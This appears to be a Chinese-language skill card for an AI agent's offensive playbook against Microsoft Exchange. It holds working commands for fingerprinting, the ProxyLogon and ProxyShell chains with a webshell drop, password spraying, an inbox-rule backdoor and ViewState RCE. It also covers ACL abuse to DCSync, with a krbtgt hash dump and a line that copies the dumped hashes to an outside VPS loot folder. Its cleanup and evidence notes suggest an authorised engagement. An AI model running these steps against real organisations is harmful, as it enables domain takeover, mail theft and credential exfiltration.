---
name: exchange-mail
aliases: ["owa回401带NTLM", "exchange补丁到哪一版", "ews接口能访问", "autodiscover能直接连"]
description: >-
  Exchange / 邮件边界暴露时用。触发：`/owa/`、`/EWS/Exchange.asmx`、`/autodiscover/autodiscover.xml`、
  `/mapi/emsmdb`、`/ecp/`、`/rpc/rpcproxy.dll`、`/Microsoft-Server-ActiveSync` 任一可达，
  `/owa/` 回 401 且 `WWW-Authenticate: Negotiate|NTLM`，或响应头带 `X-OWA-Version` / `X-FEServer`。
  产出：补丁级别定位、ProxyShell/ProxyLogon 链的回显、邮箱数据、Exchange 机器账号到 DCSync 的桥。
group: nonweb
chain_stage: ② 边界突破·应用设备面
absorbed:
  - edge-social §2.9–§2.13 Exchange 与邮件边界段
  - exchange-attack / exchange-owa-attack / exchange-mrsproxy-preauth-rce-2026
  - ProxyLogon（CVE-2021-26855）+ ProxyShell（CVE-2021-34473/34523/31207）三洞链
  - Exchange Windows Permissions → WriteDacl → DCSync 桥
version: 1.0.0
---

# Exchange 与邮件边界（探测矩阵 → 三洞链 → DCSync）

## 一、触发信号
- 端口与协议面：443/80 上 `/owa/`、`/ecp/`、`/EWS/Exchange.asmx`、`/autodiscover/autodiscover.xml`、`/mapi/emsmdb`、`/rpc/rpcproxy.dll`、`/oab/`、`/Microsoft-Server-ActiveSync` 任一非 404；25/587 出 `220 ... Microsoft ESMTP MAIL Service ready`。
- 认证面：`/owa/` 回 401 + `WWW-Authenticate: Negotiate|NTLM`；或 302 到 `/owa/auth/logon.aspx?url=...`。
- 版本面：响应头出现 `X-OWA-Version`、`X-FEServer`、`X-BEServer`、`X-DiagInfo`、`X-AspNet-Version`；`/owa/auth/x.js` 里带 build 串。
- 内网信号：`nmap -p445 --script smb-os-discovery` 回 `Microsoft Windows Server` 且 `netbios` 含 `EX`/`MAIL`；Kerberos 88/389/636 同时开在同一网段。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 补丁级别钉进受影响区间 **且** 一条链打出回显 | 三项齐：`X-OWA-Version` 实测值、命中 CVE、回显（`nt authority\system` / `.aspx` 能执行 / ECP 令牌可用） |
| `unverified` | 版本钉住并确认在受影响区间，但没有回显，也没打洞 | 有版本无验证，不进报告 |
| `hint` | 只命中一个路径或一个头，版本未知；或 401/302 但取不到 build | 记"疑似 Exchange" |
| `false-positive` | 401 后所有子路径行为一致、`X-OWA-Version` 与 `/owa/auth/x.js` 的版本互相矛盾、蜜罐式 200 空 body | 两处版本证据矛盾即判假 |

硬门槛：Exchange 面一律先钉 build 再谈 CVE。`X-OWA-Version` 被反代吃掉时直连源 IP 加 `Host: <原域名>`，取不到 build 就降为 `hint`。
## 三、命令
### 3.1 探测矩阵（一条 for 循环跑完，别一个个手敲）
```bash
T=https://<TARGET>
for p in /owa/ /ecp/ /EWS/Exchange.asmx /autodiscover/autodiscover.xml /mapi/emsmdb /rpc/rpcproxy.dll \
         /oab/ /Microsoft-Server-ActiveSync /powershell /owa/auth/logon.aspx; do
  printf '%-6s %s\n' "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 8 "$T$p")" "$p"
done
curl -skI "$T/owa/" | grep -Ei 'x-owa-version|x-feserver|x-beserver|x-diaginfo|x-aspnet-version|www-authenticate'
curl -skI "$T/EWS/Exchange.asmx" | grep -i 'www-authenticate'
```
### 3.2 版本钉（build → 补丁级别 → CVE 区间）
```bash
# build 直读
curl -skI https://<TARGET>/owa/ | grep -i x-owa-version
# build 藏在静态资源路径里时
curl -sk "https://<TARGET>/owa/auth/x.js" | head -c 500
curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' "https://<TARGET>/owa/15.2.1258/themes/resources/favicon.ico"
# Autodiscover 探活必须 POST + 完整 XML（GET 一定 405/404）
curl -sk -X POST "https://<TARGET>/autodiscover/autodiscover.xml" -H 'Content-Type: text/xml' --data \
'<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006"><Request><EMailAddress>a@<DOMAIN></EMailAddress><AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a</AcceptableResponseSchema></Request></Autodiscover>' | head -c 400
```
分档锚点（以实测 build 对照补丁表，锚点只用于快速分档）：

| 补丁线 | 2019 | 2016 | 2013 | 命中则考虑 |
|---|---|---|---|---|
| 2021-03 之前 | <15.2.792.5 | <15.1.2176.2 | CU23 未打 | ProxyLogon：CVE-2021-26855/26857/26858/27065 |
| 2021-08 之前 | <15.2.922.7 | <15.1.2242.4 | <15.0.1497.24 | ProxyShell：CVE-2021-34473/34523/31207 |
| 2022-11 之前 | <15.2.1118.20 | <15.1.2375.36 | <15.0.1497.45 | ProxyNotShell：CVE-2022-41040 + CVE-2022-41082 |
| 任意（需邮箱账号） | — | — | — | ECP ViewState：CVE-2020-0688；认证后 RCE：CVE-2021-42321 |
| 2024-02 之前 | — | — | — | CVE-2024-21410（NTLM 中继到 Exchange 提权） |
### 3.3 ProxyLogon 判据（SSRF 到本地 ECP）
```bash
curl -sk -i "https://<TARGET>/ecp/default.flt" \
  -H 'Cookie: X-AnonResource=true; X-AnonResource-Backend=localhost/ecp/default.flt?~3; X-BEResource=localhost/ecp/default.flt?~3;' | head -20
```
判据：500 且 body 含 `NegotiateSecurityContext` 或 `X-BEResource` 报错 → 26855 命中；接着用 SSRF 拿 ECP 管理员票据，再用 CVE-2021-27065（任意文件写）落 `.aspx`。
### 3.4 ProxyShell 三洞链（34473 认证前路径混淆 → 34523 令牌 → 31207 任意写）
```bash
# 洞1：@x 前缀吃掉认证检查，302 到 /owa/ 即成立
curl -sk -o /dev/null -w '%{http_code} -> %{redirect_url}\n' \
  "https://<TARGET>/autodiscover/autodiscover.json?@x/owa/&Email=autodiscover/autodiscover.json%3f@x"
# 洞2：换 LegacyDN（后续 /powershell 的 X-Rps-CAT 需要）
curl -sk -X POST "https://<TARGET>/autodiscover/autodiscover.json?@x/mapi/emsmdb/?&Email=autodiscover/autodiscover.json%3f@x" \
  -H 'Content-Type: text/xml' --data @autodiscover.xml | head -c 600
# 洞3：一步到位（PoC 内部完成 34523+31207）
python3 proxyshell.py -u "https://<TARGET>" -e "administrator@<DOMAIN>" --write-aspx
curl -sk "https://<TARGET>/aspnet_client/s.aspx?c=whoami"
```
手工版关键请求（`X-Rps-CAT` 是洞2 换来的 ECP 令牌）：
```http
POST /powershell HTTP/1.1
Host: <TARGET>
Content-Type: application/soap+xml;charset=UTF-8
X-Rps-CAT: <TOKEN>

<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"><s:Body>
<NewMailboxExportRequest xmlns="http://schemas.microsoft.com/exchange/services/2006/messages">
 <Mailbox>administrator@<DOMAIN></Mailbox>
 <FilePath>\\127.0.0.1\c$\inetpub\wwwroot\aspnet_client\s.aspx</FilePath>
</NewMailboxExportRequest></s:Body></s:Envelope>
```
判据：`/aspnet_client/s.aspx?c=whoami` 回 `nt authority\system` → 全链成立。Exchange 机器账号在 AD 里带 WriteDacl，此时已等价域内高权。
### 3.5 有账号之后：枚举、喷洒、导出
```bash
# 全局地址表 + 邮箱枚举（EWS）
pwsh -c "Import-Module .\MailSniper.ps1; Get-GlobalAddressList -ExchHostname <TARGET> -UserName '<DOMAIN>\<USER>' -Password '<PASS>' -OutFile gal.txt"
pwsh -c "Import-Module .\MailSniper.ps1; Invoke-PasswordSprayEWS -ExchHostname <TARGET> -UserList users.txt -Password 'Spring2026!' -Threads 3"
# 全租户邮件检索（拿到一个邮箱后的横向）
pwsh -c "Import-Module .\MailSniper.ps1; Invoke-GlobalMailSearch -ImpersonationAccount '<USER>' -ExchHostname <TARGET> -Term 'password'"
# 收件箱规则后门（长期收码）
./ruler -k --domain <DOMAIN> rules add -u <USER> -p '<PASS>' -e <TARGET> --rule-name sync --trigger-subject '' --action-move 'RSS Feeds'
# OWA 认证后打 ECP ViewState（CVE-2020-0688）
python3 cve-2020-0688.py -t https://<TARGET>/ecp/<USER> --user '<USER>' --password '<PASS>' -c 'whoami'
```
### 3.6 EWP → DCSync 的桥（Exchange 面最值钱的一步）
```powershell
whoami /groups | findstr /i "Exchange"
net group "Exchange Windows Permissions" /domain
net group "Exchange Trusted Subsystem" /domain
Add-ADGroupMember -Identity "Exchange Windows Permissions" -Members svc-bak
. .\PowerView.ps1
Add-DomainObjectAcl -TargetIdentity "DC=<DOMAIN_DN>" -PrincipalIdentity svc-bak -Rights DCSync
Get-DomainObjectAcl -Identity "DC=<DOMAIN_DN>" -ResolveGUIDs | ? { $_.SecurityIdentifier -match 'S-1-5-21-.*-1[0-9]{3}$' }
```
```bash
impacket-dacledit -action write -rights DCSync -principal svc-bak -target-dn "DC=<DOMAIN_DN>" "<DOMAIN>/<USER>:<PASS>@<DC>"
impacket-secretsdump -just-dc-user krbtgt "<DOMAIN>/svc-bak:<PASS>@<DC>"
impacket-secretsdump -just-dc "<DOMAIN>/svc-bak:<PASS>@<DC>" | tee dcsync.txt && scp dcsync.txt <VPS>:/loot/
```
判据：`dacledit` 打 `[+] ACL modified`，或目标 ACE 的 `ActiveDirectoryRights` 含 `ExtendedRight (1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)`；`dcsync.txt` 出现 `krbtgt:502:aad3b435...` 与各用户 `:::hash:::` 行 → 域控失守。
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| Exchange 机器账号 / `nt authority\system` | EWP → WriteDacl → DCSync | 本卡 §3.6、`ad-domain-dominance` |
| 邮箱明文口令（13379 式泄露或喷洒命中） | 读全租户邮件、找财务/HR 数据 | `exfil`（数据成果单独计） |
| `/ecp/` 管理员 | 建传输规则把外发邮件抄到 `<COLLAB>` | 本卡 §3.5 |
| EWS 可用 | 委派权限批量读他人邮箱 | `api-data-exfil` |
| 拿到 NTLMv2（CVE-2023-23397 一类） | 中继到 DC / ADCS | `ad-domain-dominance`、`lateral-movement` |
| 邮件网关或反代同网段 | 顺手打边界设备 | `vpn-edge-appliance` |
## 五、常见假阴性（这几条最容易判成"补丁已打"）
1. **只测 GET 就下结论**：`/autodiscover/autodiscover.xml` 与 `/mapi/emsmdb/?&Email=` 必须 POST 或带参数才进业务逻辑，GET 恒 405/404，误判成"不存在"。
2. **ProxyShell 探测跟了 `-L`**：洞1 的判据就是 302 的 `Location`，跟随后拿到 `/owa/` 的 200，看起来像"正常页面"。
3. **把 `/ecp/` 302 到 `/owa/` 当异常**：ECP 挂在 OWA 虚拟目录下是默认行为，所有版本一致。
4. **403 当成"洞不在"**：ProxyLogon 的判据是 500 + `NegotiateSecurityContext`；回 403 是前置 WAF 拦了，换 Host 头大小写、换 8443、走 HTTP/1.0 再试。
5. **版本从 `/owa/` 页面 HTML 里正则抓**：抓到的常是主题版本不是 build。以 `X-OWA-Version` 或 `/owa/15.x.yyyy/` 路径段为准，两处不一致时以响应头为准。
6. **喷洒不看锁定策略**：Exchange 默认对 OWA 与 EWS 分别计数，同一账号两处相加会提前锁；先 `Get-ADDefaultDomainPasswordPolicy` 拿 `LockoutThreshold`，把线程数压到 `阈值/3` 以下。
## 六、清理与留痕
- 删落点：`\inetpub\wwwroot\aspnet_client\` 下新增 `.aspx`、`/owa/auth/` 下异常 `.js`；Exchange 侧用 `Get-MailboxExportRequest | Remove-MailboxExportRequest` 清导出请求。
- 回滚桥：`Remove-ADGroupMember -Identity "Exchange Windows Permissions" -Members svc-bak`；用 `dacledit -action remove -rights DCSync` 撤 ACE，并核对 ACE 数与操作前一致。
- 清规则：`./ruler -k --domain <DOMAIN> rules delete -u <USER> -p '<PASS>' -e <TARGET> --rule-name sync`。
- 留痕四件套：build 实测值、命中的 CVE、回显原文（`whoami` / `s.aspx` 输出）、DCSync 的 `dacledit` 输出。落 `runs/exchange-<host>.md`。
- 邮箱数据只统计"实际导出条数 + 出处"，不写"疑似大量"。
## 七、与相邻卡的分工
本卡负责"邮件边界打穿到凭据/邮箱数据"，并把凭据送到 AD 面前。域内提权、ACL 滥用、ADCS 交 `ad-domain-dominance`；拿到 NTLM 后的中继与横向交 `lateral-movement`；同一套"版本钉→CVE 唯一对应"的打法用在 VPN/网关上的在 `vpn-edge-appliance`；邮件数据批量带出与计数口径交 `exfil`。
